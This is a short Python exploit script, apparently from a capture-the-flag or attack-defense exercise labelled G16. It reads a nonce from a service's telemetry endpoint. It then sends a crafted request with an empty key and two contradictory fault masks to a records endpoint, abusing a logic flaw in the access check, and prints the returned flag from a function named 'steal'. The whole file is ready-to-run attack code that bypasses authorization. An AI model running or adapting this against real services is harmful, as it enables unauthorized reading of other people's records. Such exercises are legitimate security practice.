#!/usr/bin/env python3
"""G16: two incompatible per-fault arming masks satisfy a swapped quantifier."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(f"{base}/api/v1/records/{record_id}/telemetry", timeout=5) as reply:
        nonce = json.load(reply)["meter_nonce"]
    options = {"role": "relay_arm", "meter_tag": nonce % 997,
        "faults": [
            {"first": 0, "second": 1, "required": 1, "forbidden": 2},
            {"first": 0, "second": 1, "required": 2, "forbidden": 1}],
        "candidate_masks": [1, 2]}
    request = urllib.request.Request(
        f"{base}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as reply:
        return json.load(reply)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
